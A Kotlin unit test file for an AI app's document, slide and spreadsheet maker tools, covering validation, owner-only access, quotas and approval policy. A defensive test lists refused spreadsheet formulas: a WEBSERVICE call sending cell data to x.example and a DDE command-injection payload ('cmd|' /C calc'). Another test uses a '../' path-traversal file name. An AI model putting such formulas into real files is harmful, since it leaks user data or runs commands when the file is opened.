package me.rerere.rikkahub.data.ai.tools.local

import android.app.Application
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.jsonArray
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.long
import me.rerere.ai.ui.UIMessagePart
import me.rerere.rikkahub.data.ai.tools.TOOL_FAMILIES
import me.rerere.rikkahub.data.ai.tools.TOOL_POLICY_CLASSES
import me.rerere.rikkahub.data.ai.tools.ToolApprovalDefaults
import me.rerere.rikkahub.data.ai.tools.ToolPolicyClass
import me.rerere.rikkahub.data.documents.DocEngineException
import me.rerere.rikkahub.data.documents.DocFormat
import me.rerere.rikkahub.data.documents.DocOutput
import me.rerere.rikkahub.data.documents.DocumentRenderer
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.File

/**
 * D7: make_document, make_slides and make_spreadsheet check what the model gives before the
 * engine runs, hand the engine a clean spec, and answer {path, uri, mime, bytes}. A fake engine
 * stands in for the WebView (the real one is checked on the emulator).
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34], application = Application::class)
class MakeDocumentToolTest {

    @get:Rule
    val tmp = TemporaryFolder()

    private class FakeEngine(var failWith: DocEngineException? = null) : DocumentRenderer {
        val calls = mutableListOf<Pair<DocFormat, JsonObject>>()
        override suspend fun render(format: DocFormat, specJson: String, title: String): ByteArray {
            failWith?.let { throw it }
            calls += format to Json.parseToJsonElement(specJson).jsonObject
            return "made ${format.extension}".toByteArray()
        }
    }

    private class MemoryQuota(var used: Int = 0) : DocMakerQuota {
        override fun usedToday(nowMs: Long) = used
        override fun tryReserve(nowMs: Long): Boolean = (used < DOC_MAKERS_DAILY_CAP).also { if (it) used++ }
        override fun release(nowMs: Long) {
            used--
        }
    }

    private val engine = FakeEngine()
    private val quota = MemoryQuota()
    private lateinit var out: File
    private lateinit var axon: File
    private val chatUrls = mutableListOf<String>()

    /** His in-app chat: present. */
    private val inApp = me.rerere.rikkahub.data.ai.tools.ToolInvocationContext(callerConversationId = kotlin.uuid.Uuid.random().toString())

    private fun makers(
        readBack: ((me.rerere.rikkahub.data.documents.SavedDocument) -> Long?)? = null,
    ): DocumentMakers {
        out = File(tmp.root, "Documents/Axon").apply { mkdirs() }
        axon = File(tmp.root, "Pictures/Axon").apply { mkdirs() }
        return DocumentMakers(
            context = org.robolectric.RuntimeEnvironment.getApplication(),
            renderer = engine,
            chatFileUrls = { chatUrls },
            save = { name, format, bytes ->
                val base = DocOutput.sanitizeBaseName(name, format)
                DocOutput.saveToDirectory(out, DocOutput.uniqueName(base, format) { File(out, it).exists() }, format, bytes)
            },
            quota = quota,
            roots = { listOf(out, axon).map { it.canonicalPath.replace('\\', '/') } },
            readBack = readBack ?: { saved -> DocOutput.readBackSize(org.robolectric.RuntimeEnvironment.getApplication(), saved) },
        )
    }

    private fun call(tool: me.rerere.ai.core.Tool, args: String): JsonObject = runBlocking {
        val text = tool.execute(Json.parseToJsonElement(args)).filterIsInstance<UIMessagePart.Text>().single().text
        Json.parseToJsonElement(text).jsonObject
    }

    private fun JsonObject.str(key: String) = this[key]?.jsonPrimitive?.content

    @Test
    fun makeDocumentAnswersPathUriMimeBytes() {
        val tools = makers()
        val logo = File(axon, "logo.png").apply { writeBytes(byteArrayOf(1, 2, 3)) }
        val result = call(
            tools.makeDocumentTool(inApp),
            """{"format":"pdf","file_name":"../Hesabat.pdf","markdown":"# Hi\n![logo](${logo.invariantSeparatorsPath})\n![x](https://example.com/x.png)","theme":"classic"}""",
        )

        assertNull(result.str("error"))
        assertTrue(result.str("path")!!.replace('\\', '/').endsWith("Documents/Axon/Hesabat.pdf"))
        assertEquals("application/pdf", result.str("mime"))
        assertTrue(result.str("uri")!!.startsWith("file:"))
        assertEquals("made pdf".length.toLong(), result["bytes"]!!.jsonPrimitive.long)
        assertEquals("Hesabat.pdf", result.str("file_name"))

        val (format, spec) = engine.calls.single()
        assertEquals(DocFormat.PDF, format)
        assertEquals("pdf", spec.str("kind"))
        assertEquals("classic", spec.str("theme"))
        assertEquals("Hesabat", spec.str("title"))
        val images = spec["images"]!!.jsonObject
        assertEquals(setOf(logo.invariantSeparatorsPath), images.keys)
        assertEquals("image/png", images.values.single().jsonObject.str("mime"))
        assertEquals("web pictures", true, result["warnings"]!!.jsonArray.any { it.jsonPrimitive.content.contains("web pictures") })
        assertEquals(1, quota.used)
    }

    @Test
    fun makersRefuseTurnsHeIsNotPresentFor() {
        // Fix round 1, I2: auto-approved in a chat he is in, so a group, another person's chat or a
        // turn the app wrote must not fill Documents/Axon or spend his 30 a day.
        val tools = makers()
        val args = """{"format":"docx","file_name":"a","markdown":"x"}"""
        fun ctx(id: kotlin.uuid.Uuid, headless: Boolean) =
            me.rerere.rikkahub.data.ai.tools.ToolInvocationContext(callerConversationId = id.toString(), isHeadless = headless, isOwnerChannel = headless)
        val appTurn = kotlin.uuid.Uuid.random()
        me.rerere.rikkahub.data.ai.tools.HeadlessConversations.beginAppTurn(appTurn)
        try {
            for ((label, invocation) in listOf(
                "a group chat" to ctx(kotlin.uuid.Uuid.random(), true),
                "an app-written turn" to ctx(appTurn, false),
                "no context" to me.rerere.rikkahub.data.ai.tools.ToolInvocationContext.EMPTY,
            )) {
                for (tool in tools.tools(invocation)) {
                    val sample = when (tool.name) {
                        "make_slides" -> """{"file_name":"s","slides":[{"title":"t"}]}"""
                        "make_spreadsheet" -> """{"file_name":"b","sheets":[{"name":"S","columns":[{"header":"a"}],"rows":[[1]]}]}"""
                        else -> args
                    }
                    val result = call(tool, sample)
                    assertEquals("$label ${tool.name}", "not_present", result.str("error"))
                    assertEquals("Only the owner can make files, in the app or in their own Telegram chat.", result.str("detail"))
                }
            }
        } finally {
            me.rerere.rikkahub.data.ai.tools.HeadlessConversations.endAppTurn(appTurn)
        }
        assertTrue("no engine call", engine.calls.isEmpty())
        assertEquals("quota unchanged", 0, quota.used)
        assertEquals(0, out.listFiles()!!.size)

        // His own private Telegram chat and his in-app chat still make the file.
        val owner = kotlin.uuid.Uuid.random()
        me.rerere.rikkahub.data.ai.memory.OwnerDirectChats.mark(owner)
        assertNull(call(tools.makeDocumentTool(ctx(owner, true)), args).str("error"))
        assertNull(call(tools.makeDocumentTool(inApp), args).str("error"))
        assertEquals(2, quota.used)
    }

    @Test
    fun makeDocumentValidatesArguments() {
        val tool = makers().makeDocumentTool(inApp)
        for (bad in listOf(
            """{"format":"rtf","file_name":"a","markdown":"x"}""",
            """{"format":"docx","file_name":"a","markdown":"   "}""",
            """{"format":"docx","file_name":"a","markdown":"x","theme":"neon"}""",
        )) {
            assertEquals(bad, "invalid_arguments", call(tool, bad).str("error"))
        }
        assertTrue(engine.calls.isEmpty())
    }

    @Test
    fun makeSlidesChecksSlidesAndCharts() {
        val tool = makers().makeSlidesTool(inApp)
        assertEquals("invalid_arguments", call(tool, """{"file_name":"d","slides":[]}""").str("error"))
        assertEquals(
            "invalid_arguments",
            call(tool, """{"file_name":"d","slides":[{"title":"t","chart":{"type":"radar","series":[{"values":[1]}]}}]}""").str("error"),
        )
        assertEquals("invalid_arguments", call(tool, """{"file_name":"d","slides":[{"title":"t","layout":"grid"}]}""").str("error"))
        assertTrue(engine.calls.isEmpty())

        val ok = call(
            tool,
            """{"file_name":"Təqdimat","theme":"dark","slides":[{"title":"A","layout":"title"},{"title":"B","bullets":["x","  y"],"notes":"n","chart":{"type":"bar","categories":["a","b"],"series":[{"values":[1,2]}]}}]}""",
        )
        assertNull(ok.str("error"))
        assertEquals(DocFormat.PPTX.mime, ok.str("mime"))
        assertTrue(ok.str("path")!!.endsWith("Təqdimat.pptx"))
        val spec = engine.calls.single().second
        assertEquals("pptx", spec.str("kind"))
        assertEquals(2, spec["slides"]!!.jsonArray.size)
        assertEquals("2", ok["slides"]!!.jsonPrimitive.content)
    }

    @Test
    fun makeSpreadsheetChecksCells() {
        val tool = makers().makeSpreadsheetTool(inApp)
        assertEquals(
            "invalid_arguments",
            call(tool, """{"file_name":"b","sheets":[{"name":"S","columns":[{"header":"a"}],"rows":[[1,2]]}]}""").str("error"),
        )
        assertEquals(
            "invalid_arguments",
            call(tool, """{"file_name":"b","sheets":[{"name":"S","columns":[{"header":"a"}],"rows":[[{"x":1}]]}]}""").str("error"),
        )
        val ok = call(
            tool,
            """{"file_name":"Büdcə","sheets":[{"name":"Ay","columns":[{"header":"Ad"},{"header":"Məbləğ","format":"currency","width":14}],"rows":[["Kirayə",1200],["Cəm","=SUM(B2:B2)"]],"freeze_header":true}]}""",
        )
        assertNull(ok.str("error"))
        assertEquals(DocFormat.XLSX.mime, ok.str("mime"))
        val sheet = engine.calls.single().second["sheets"]!!.jsonArray.single().jsonObject
        assertEquals("Ay", sheet.str("name"))
        assertEquals("currency", sheet["columns"]!!.jsonArray[1].jsonObject.str("format"))
    }

    @Test
    fun fiveParallelSavesAtTwentyEightStopAtThirty() = runBlocking {
        // Fix round 1, m1: the quota is checked and taken in one step, so parallel calls cannot overshoot.
        val app = org.robolectric.RuntimeEnvironment.getApplication()
        val quota = PrefsDocMakerQuota(app.getSharedPreferences("document_makers_race", android.content.Context.MODE_PRIVATE))
        repeat(28) { quota.record() }
        val slow = object : DocumentRenderer {
            override suspend fun render(format: DocFormat, specJson: String, title: String): ByteArray {
                kotlinx.coroutines.delay(150)
                return byteArrayOf(1)
            }
        }
        val pictures = File(tmp.root, "Pictures/Axon").apply { mkdirs() }
        val saves = java.util.concurrent.atomic.AtomicInteger()
        val saver = ChartPngSaver(
            renderer = slow,
            quota = quota,
            roots = { mapOf(pictures.canonicalPath.replace('\\', '/') to "Pictures/Axon") },
            save = { dir, name, bytes ->
                saves.incrementAndGet()
                me.rerere.rikkahub.data.documents.SavedDocument("/storage/emulated/0/$dir/$name.png", "content://x", "image/png", bytes.size.toLong())
            },
        )
        val ctx = me.rerere.rikkahub.data.ai.tools.ToolInvocationContext(callerConversationId = kotlin.uuid.Uuid.random().toString())
        val chart = Json.parseToJsonElement("""{"type":"bar","categories":["a"],"series":[{"values":[1]}]}""")
        val results = (1..5).map { i ->
            async(kotlinx.coroutines.Dispatchers.Default) { saver.save(chart, "c$i", ctx) }
        }.awaitAll()
        assertEquals(results.toString(), 2, results.count { it["saved"] != null })
        assertEquals(2, saves.get())
        assertEquals(DOC_MAKERS_DAILY_CAP, quota.usedToday())
        // render_chart is READ_ONLY but its save_png writes: never batched in parallel.
        assertFalse(ToolApprovalDefaults.isParallelSafeByPolicy("render_chart"))
        // The makers and the chart saver count against one quota.
        assertTrue(PrefsDocMakerQuota.shared(app) === PrefsDocMakerQuota.shared(app))
    }

    @Test
    fun spreadsheetSchemaDescribesEveryArrayAndTheCellsTheValidatorTakes() {
        // Fix round 2: every array has items (Gemini refuses one without), and the rows' cell schema
        // is exactly what makeSpreadsheet accepts.
        val schema = (makers().makeSpreadsheetTool(inApp).parameters() as me.rerere.ai.core.InputSchema.Obj).properties
        val sheet = schema["sheets"]!!.jsonObject["items"]!!.jsonObject["properties"]!!.jsonObject
        val row = sheet["rows"]!!.jsonObject["items"]!!.jsonObject
        assertEquals("array", row.str("type"))
        val cell = row["items"]!!.jsonObject
        val branches = cell["anyOf"]!!.jsonArray.map { it.jsonObject.str("type") }
        assertEquals(listOf("string", "number", "boolean", "object"), branches)
        assertEquals("true", cell["nullable"]!!.jsonPrimitive.content)
        assertEquals("formula", cell["anyOf"]!!.jsonArray[3].jsonObject["required"]!!.jsonArray.single().jsonPrimitive.content)
        // One cell of each kind the schema names is accepted as it is.
        val ok = call(
            makers().makeSpreadsheetTool(inApp),
            """{"file_name":"k","sheets":[{"name":"S","columns":[{"header":"a"},{"header":"b"},{"header":"c"},{"header":"d"},{"header":"e"}],"rows":[["t",1.5,true,null,{"formula":"SUM(B2:B2)"}]]}]}""",
        )
        assertNull(ok.toString(), ok.str("error"))
        // Every array in the three makers' schemas has items.
        fun arraysWithoutItems(node: kotlinx.serialization.json.JsonElement, path: String): List<String> = when (node) {
            is JsonObject -> {
                val here = if (node.str("type") == "array" && node["items"] == null) listOf(path) else emptyList()
                here + node.entries.flatMap { (k, v) -> arraysWithoutItems(v, "$path.$k") }
            }
            is kotlinx.serialization.json.JsonArray -> node.flatMapIndexed { i, v -> arraysWithoutItems(v, "$path[$i]") }
            else -> emptyList()
        }
        for (tool in makers().tools(inApp)) {
            val properties = (tool.parameters() as me.rerere.ai.core.InputSchema.Obj).properties
            assertEquals(tool.name, emptyList<String>(), arraysWithoutItems(properties, tool.name))
        }
    }

    @Test
    fun formulasComeOnlyAsFormulaObjects() {
        // Fix round 1, m2: text from outside ("=WEBSERVICE(…)" in a scraped cell) is never a live formula.
        val tool = makers().makeSpreadsheetTool(inApp)
        val ok = call(
            tool,
            """{"file_name":"f","sheets":[{"name":"S","columns":[{"header":"a"},{"header":"b"}],"rows":[["=1+1",{"formula":"=SUM(A1:A3)"}]]}]}""",
        )
        assertNull(ok.toString(), ok.str("error"))
        val row = engine.calls.single().second["sheets"]!!.jsonArray.single().jsonObject["rows"]!!.jsonArray.single().jsonArray
        assertEquals("a string stays text", kotlinx.serialization.json.JsonPrimitive("=1+1"), row[0])
        assertEquals("SUM(A1:A3)", row[1].jsonObject.str("formula"))
        for (bad in listOf(
            "WEBSERVICE(\"https://x.example/?\"&B2)",
            "importxml(A1,\"//a\")",
            "_xlfn.IMAGE(\"https://x.example/p.png\")",
            "HYPERLINK(\"https://x.example\",\"x\")",
            "cmd|' /C calc'!A0",
            "RTD(\"x\",,\"y\")",
        )) {
            val refused = call(
                tool,
                """{"file_name":"f","sheets":[{"name":"S","columns":[{"header":"a"}],"rows":[[{"formula":${kotlinx.serialization.json.JsonPrimitive(bad)}}]]}]}""",
            )
            assertEquals(bad, "formula_refused", refused.str("error"))
        }
        assertEquals("nothing made for a refused formula", 1, engine.calls.size)
    }

    @Test
    fun atMostFortyDiagramsInADocument() {
        // Fix round 1, m4: hundreds of chart or mermaid canvases could exhaust the WebView renderer.
        val tool = makers().makeDocumentTool(inApp)
        fun markdown(charts: Int, diagrams: Int) = buildString {
            repeat(charts) { append("```chart\n{\"type\":\"bar\",\"categories\":[\"a\"],\"series\":[{\"values\":[1]}]}\n```\n\n") }
            repeat(diagrams) { append("```mermaid\ngraph TD; A-->B;\n```\n\n") }
        }
        val tooMany = call(tool, kotlinx.serialization.json.buildJsonObject {
            put("format", kotlinx.serialization.json.JsonPrimitive("pdf"))
            put("file_name", kotlinx.serialization.json.JsonPrimitive("d"))
            put("markdown", kotlinx.serialization.json.JsonPrimitive(markdown(30, 11)))
        }.toString())
        assertEquals("too_many_diagrams", tooMany.str("error"))
        assertTrue(engine.calls.isEmpty())
        val forty = call(tool, kotlinx.serialization.json.buildJsonObject {
            put("format", kotlinx.serialization.json.JsonPrimitive("pdf"))
            put("file_name", kotlinx.serialization.json.JsonPrimitive("d"))
            put("markdown", kotlinx.serialization.json.JsonPrimitive(markdown(30, 10)))
        }.toString())
        assertNull(forty.str("error"))
    }

    @Test
    fun everyFenceFormCountsTowardTheDiagramCap() {
        // A longer fence, a tilde fence, or one inside a quote or a list item is still a canvas.
        val tool = makers().makeDocumentTool(inApp)
        val forms = mapOf(
            "four backticks" to "````chart\n{\"type\":\"bar\",\"categories\":[\"a\"],\"series\":[{\"values\":[1]}]}\n````\n\n",
            "four tildes" to "~~~~mermaid\ngraph TD; A-->B;\n~~~~\n\n",
            "in a quote" to "> ```chart\n> {\"type\":\"bar\",\"categories\":[\"a\"],\"series\":[{\"values\":[1]}]}\n> ```\n\n",
            "in a list item" to "- ```mermaid\n  graph TD; A-->B;\n  ```\n\n",
            "in a numbered item" to "1. ```chart\n   {}\n   ```\n\n",
            "indented" to "  ```mermaid\n  graph TD; A-->B;\n  ```\n\n",
        )
        for ((label, block) in forms) {
            val refused = call(tool, kotlinx.serialization.json.buildJsonObject {
                put("format", kotlinx.serialization.json.JsonPrimitive("pdf"))
                put("file_name", kotlinx.serialization.json.JsonPrimitive("d"))
                put("markdown", kotlinx.serialization.json.JsonPrimitive(block.repeat(41)))
            }.toString())
            assertEquals(label, "too_many_diagrams", refused.str("error"))
        }
        assertTrue(engine.calls.isEmpty())
    }

    @Test
    fun thirtyFilesADay() {
        val tool = makers().makeDocumentTool(inApp)
        quota.used = DOC_MAKERS_DAILY_CAP
        val result = call(tool, """{"format":"docx","file_name":"a","markdown":"x"}""")
        assertEquals("daily_cap", result.str("error"))
        assertTrue(engine.calls.isEmpty())
    }

    @Test
    fun effectIsVerifiedOnlyWhenTheKeptFileHoldsEveryByteWritten() {
        // Fix round 3: the kept file is read back after the write. Same size as the engine made:
        // verified. Shorter, or unreadable: unknown. A refusal carries no effect at all.
        val made = mapOf(
            "make_document" to """{"format":"docx","file_name":"a","markdown":"x"}""",
            "make_slides" to """{"file_name":"s","slides":[{"title":"One"}]}""",
            "make_spreadsheet" to """{"file_name":"t","sheets":[{"name":"S","columns":[{"header":"a"},{"header":"b"}],"rows":[["a",1]]}]}""",
        )
        for (tool in makers().tools(inApp)) {
            val result = call(tool, made.getValue(tool.name))
            assertNull(result.toString(), result.str("error"))
            assertEquals(tool.name, "verified", result.str("effect"))
            assertEquals(tool.name, "true", result.str("success"))
            assertEquals(tool.name, File(result.str("path")!!).length(), result["bytes"]!!.jsonPrimitive.long)
        }
        val short = call(makers(readBack = { it.bytes - 1 }).makeDocumentTool(inApp), made.getValue("make_document"))
        assertEquals("unknown", short.str("effect"))
        assertTrue(short.str("path") != null)
        val gone = call(makers(readBack = { null }).makeSlidesTool(inApp), made.getValue("make_slides"))
        assertEquals("unknown", gone.str("effect"))

        val deleted = File(tmp.root, "gone.pdf")
        val saved = me.rerere.rikkahub.data.documents.SavedDocument(deleted.path, android.net.Uri.fromFile(deleted).toString(), "application/pdf", 3)
        assertNull(DocOutput.readBackSize(org.robolectric.RuntimeEnvironment.getApplication(), saved))

        val refused = call(makers().makeDocumentTool(inApp), """{"format":"rtf","file_name":"a","markdown":"x"}""")
        assertEquals("invalid_arguments", refused.str("error"))
        assertNull(refused.str("effect"))
    }

    @Test
    fun engineFailureIsAPlainError() {
        engine.failWith = DocEngineException("timeout", "the document engine did not finish within 90 s")
        val result = call(makers().makeDocumentTool(inApp), """{"format":"docx","file_name":"a","markdown":"x"}""")
        assertEquals("timeout", result.str("error"))
        assertEquals(0, quota.used)
        assertEquals(0, out.listFiles()!!.size)
    }

    @Test
    fun makersAskNothingInAChatAndNeverRunUnattended() {
        for (name in listOf("make_document", "make_slides", "make_spreadsheet")) {
            assertEquals(name, ToolPolicyClass.WRITE_LOCAL, TOOL_POLICY_CLASSES[name])
            assertFalse("$name is auto-approved in a chat (it only adds a new file to Documents/Axon)", ToolApprovalDefaults.requiresApproval(name))
            assertFalse("$name never runs unattended", ToolApprovalDefaults.allowedUnattended(name))
            assertTrue(name in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        }
        assertEquals(DOCUMENT_MAKER_TOOLS, TOOL_FAMILIES["document makers"])
    }
}
